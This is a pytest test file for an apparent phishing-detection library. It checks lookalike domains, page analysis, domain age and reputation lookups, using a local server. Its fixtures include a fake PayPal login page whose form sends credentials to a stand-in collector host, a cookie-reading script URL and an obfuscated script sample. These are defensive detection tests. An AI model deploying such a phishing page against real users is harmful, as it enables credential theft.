"""Website checker tests. Uses a tiny local web server, so no real website is contacted."""
import io
import json
import threading
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from phishguard import website

FAKE_LOGIN = b"""<html><head><title>PayPal - Log in to your account</title></head><body>
<h1>PayPal</h1><p>Sign in to verify your account</p>
<form action="https://collector.example.net/steal" method="post">
<input name="email"><input type="password" name="pw"><button>Log in</button></form>
<iframe src="https://tracker.example" width="0" height="0"></iframe></body></html>"""


def names(flags):
    return {f.rule for f in flags}


@pytest.fixture(autouse=True)
def no_network(monkeypatch):
    """Block RDAP / reputation calls; tests opt in explicitly."""
    monkeypatch.setattr(website, "domain_age_days", lambda host: None)
    for k in ("PHISHGUARD_VT_API_KEY", "PHISHGUARD_GSB_API_KEY", "PHISHGUARD_URLHAUS_KEY"):
        monkeypatch.delenv(k, raising=False)


def test_static_lookalike_login_on_scam_tld():
    found = names(website.static_checks("https://paypa1-secure-login.top/verify"))
    assert {"lookalike_domain", "suspicious_tld", "login_bait_url"} <= found


def test_script_link_is_critical():
    rep = website.check("javascript:alert(document.cookie)", live=False)
    assert rep.verdict == "Dangerous" and "script_url" in names(rep.flags)


def test_genuine_site_static_is_safe():
    rep = website.check("https://www.paypal.com/signin", live=False)
    assert rep.verdict == "Safe" and rep.domain == "paypal.com"


def test_qatar_domains_registrable():
    assert website.registrable_domain("www.qnb.com.qa") == "qnb.com.qa"
    assert website.registrable_domain("login.mannai.com.qa") == "mannai.com.qa"


def test_page_analysis_finds_fake_login():
    info, flags = website.analyze_page(FAKE_LOGIN.decode(), "secure-account-help.com")
    assert info["login_form"] and "paypal" in info["brands_mentioned"]
    assert {"brand_login_page", "form_posts_elsewhere", "hidden_iframe"} <= names(flags)


def test_real_brand_page_is_not_flagged_as_impersonation():
    _, flags = website.analyze_page(FAKE_LOGIN.decode().replace("collector.example.net", "www.paypal.com"), "www.paypal.com")
    assert "brand_login_page" not in names(flags)


def test_obfuscated_script():
    html = "<html><script>" + "eval(atob('x'));unescape('y');document.write('z');" + "</script></html>"
    assert "obfuscated_script" in names(website.analyze_page(html, "x.example")[1])


def test_rdap_age_parsing():
    data = {"events": [{"eventAction": "registration", "eventDate": "2026-11-15T10:00:00Z"}]}
    assert website.parse_rdap_age(data, now=datetime(2026, 11, 22, tzinfo=timezone.utc)) == 6


def test_new_domain_flag(monkeypatch):
    monkeypatch.setattr(website, "domain_age_days", lambda host: 3)
    rep = website.check("https://brand-new-shop.example/", live=False)
    assert "new_domain" in names(rep.flags) and rep.verdict == "Suspicious"


def test_reputation_hits_are_critical(monkeypatch):
    class Resp(io.BytesIO):
        def __enter__(self): return self
        def __exit__(self, *a): pass
    def fake_urlopen(req, timeout=0):
        if "virustotal" in req.full_url:
            return Resp(json.dumps({"data": {"attributes": {"last_analysis_stats": {"malicious": 9, "harmless": 60}}}}).encode())
        return Resp(json.dumps({"matches": [{"threatType": "SOCIAL_ENGINEERING"}]}).encode())
    monkeypatch.setenv("PHISHGUARD_VT_API_KEY", "k")
    monkeypatch.setenv("PHISHGUARD_GSB_API_KEY", "k")
    monkeypatch.setattr(website.urllib.request, "urlopen", fake_urlopen)
    rep = website.check("https://evil.example/login", live=False)
    assert {"vt_url_malicious", "safe_browsing_hit"} <= names(rep.flags) and rep.verdict == "Dangerous"


def test_live_check_follows_redirect_and_reads_page():
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path == "/go":
                self.send_response(302); self.send_header("Location", "/login"); self.end_headers(); return
            if self.path == "/setup.exe":
                self.send_response(200); self.send_header("Content-Type", "application/x-msdownload"); self.end_headers()
                self.wfile.write(b"MZ" + b"\0" * 50); return
            self.send_response(200); self.send_header("Content-Type", "text/html; charset=utf-8"); self.end_headers()
            self.wfile.write(FAKE_LOGIN)
        def log_message(self, *a): pass
    srv = HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        base = f"http://127.0.0.1:{srv.server_port}"
        rep = website.check(base + "/go", live=True, lookups=False)
        assert rep.live_checked and rep.final_url.endswith("/login") and len(rep.redirects) == 1
        assert rep.page["login_form"] and rep.verdict == "Dangerous"
        dl = website.check(base + "/setup.exe", live=True, lookups=False)
        assert "drive_by_download" in names(dl.flags)
    finally:
        srv.shutdown()
